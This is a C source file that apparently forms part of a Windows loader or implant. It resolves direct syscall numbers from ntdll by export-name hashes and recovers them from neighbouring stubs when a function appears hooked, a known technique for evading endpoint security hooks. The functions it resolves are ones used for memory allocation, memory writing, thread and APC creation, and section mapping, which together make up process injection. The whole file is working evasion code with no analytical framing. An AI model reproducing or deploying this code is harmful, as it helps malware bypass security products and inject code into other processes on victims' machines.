
#include <windows.h>
#include "syscalls.h"

#ifdef dbg_on
#define dbg(m) ss_dbg(m)
#else
#define dbg(m) ((void)0)
#endif

extern const unsigned int g_h_ntallocatevirtualmemory;
extern const unsigned int g_h_ntprotectvirtualmemory;
extern const unsigned int g_h_ntcreatethreadex;
extern const unsigned int g_h_ntfreevirtualmemory;
extern const unsigned int g_h_ntcreatefile;
extern const unsigned int g_h_ntreadfile;
extern const unsigned int g_h_ntcreatesection;
extern const unsigned int g_h_ntmapviewofsection;
extern const unsigned int g_h_ntunmapviewofsection;
extern const unsigned int g_h_ntqueueapcthread;
extern const unsigned int g_h_ntresumethread;
extern const unsigned int g_h_nttestalert;
extern const unsigned int g_h_ntquerysysteminformation;
extern const unsigned int g_h_ntopenprocess;
extern const unsigned int g_h_ntwritevirtualmemory;
extern const unsigned int g_h_ntcreateuserprocess;

volatile unsigned int ssn_NtAllocateVirtualMemory = 0;
volatile unsigned int ssn_NtProtectVirtualMemory = 0;
volatile unsigned int ssn_NtCreateThreadEx = 0;
volatile unsigned int ssn_NtFreeVirtualMemory = 0;
volatile unsigned int ssn_NtCreateFile = 0;
volatile unsigned int ssn_NtReadFile = 0;
volatile unsigned int ssn_NtCreateSection = 0;
volatile unsigned int ssn_NtMapViewOfSection = 0;
volatile unsigned int ssn_NtUnmapViewOfSection = 0;
volatile unsigned int ssn_NtQueueApcThread = 0;
volatile unsigned int ssn_NtResumeThread = 0;
volatile unsigned int ssn_NtTestAlert = 0;
volatile unsigned int ssn_NtQuerySystemInformation = 0;
volatile unsigned int ssn_NtOpenProcess = 0;
volatile unsigned int ssn_NtWriteVirtualMemory = 0;
volatile unsigned int ssn_NtCreateUserProcess = 0;

#define syscall_max 0x600u

static int ss_stub_ssn(const unsigned char* g, unsigned int* out) {
    unsigned int ssn;
    int i;

    if (g[0] != 0x4C || g[1] != 0x8B || g[2] != 0xD1 || g[3] != 0xB8)
        return 0;
    ssn = (unsigned int)g[4] | ((unsigned int)g[5] << 8) |
          ((unsigned int)g[6] << 16) | ((unsigned int)g[7] << 24);
    if (ssn == 0 || ssn >= syscall_max)
        return 0;

    for (i = 8; i <= 29; i++) {
        if (g[i] == 0x0F && g[i + 1] == 0x05 && g[i + 2] == 0xC3) {
            *out = ssn;
            return 1;
        }
    }
    return 0;
}

unsigned int ss_syscall_number(ctx_t* ctx, unsigned int namehash) {
    unsigned char* f;
    unsigned int n;
    int d;
    int s;
    f = (unsigned char*)ss_export_by_hash(ctx, ctx->ntdll, namehash);
    if (!f)
        return 0;
    if (ss_stub_ssn(f, &n))
        return n;
    for (d = 32; d <= 512; d += 32) {
        for (s = -1; s <= 1; s += 2) {
            if (ss_stub_ssn(f + (s * d), &n)) {
                long delta = (long)(d / 32) * s;
                long derived = (long)n - delta;

                if (derived > 0 && derived < (long)syscall_max) {
                    dbg("ssn_halo");
                    return (unsigned int)derived;
                }
            }
        }
    }
    return 0;
}

void ss_resolve_ssns(ctx_t* ctx) {
    ssn_NtAllocateVirtualMemory = ss_syscall_number(ctx, g_h_ntallocatevirtualmemory);
    ssn_NtProtectVirtualMemory = ss_syscall_number(ctx, g_h_ntprotectvirtualmemory);
    ssn_NtCreateThreadEx = ss_syscall_number(ctx, g_h_ntcreatethreadex);
    ssn_NtFreeVirtualMemory = ss_syscall_number(ctx, g_h_ntfreevirtualmemory);
    ssn_NtCreateFile = ss_syscall_number(ctx, g_h_ntcreatefile);
    ssn_NtReadFile = ss_syscall_number(ctx, g_h_ntreadfile);
    ssn_NtCreateSection = ss_syscall_number(ctx, g_h_ntcreatesection);
    ssn_NtMapViewOfSection = ss_syscall_number(ctx, g_h_ntmapviewofsection);
    ssn_NtUnmapViewOfSection = ss_syscall_number(ctx, g_h_ntunmapviewofsection);
    ssn_NtQueueApcThread = ss_syscall_number(ctx, g_h_ntqueueapcthread);
    ssn_NtResumeThread = ss_syscall_number(ctx, g_h_ntresumethread);
    ssn_NtTestAlert = ss_syscall_number(ctx, g_h_nttestalert);
    ssn_NtQuerySystemInformation = ss_syscall_number(ctx, g_h_ntquerysysteminformation);
    ssn_NtOpenProcess = ss_syscall_number(ctx, g_h_ntopenprocess);
    ssn_NtWriteVirtualMemory = ss_syscall_number(ctx, g_h_ntwritevirtualmemory);
    ssn_NtCreateUserProcess = ss_syscall_number(ctx, g_h_ntcreateuserprocess);
}
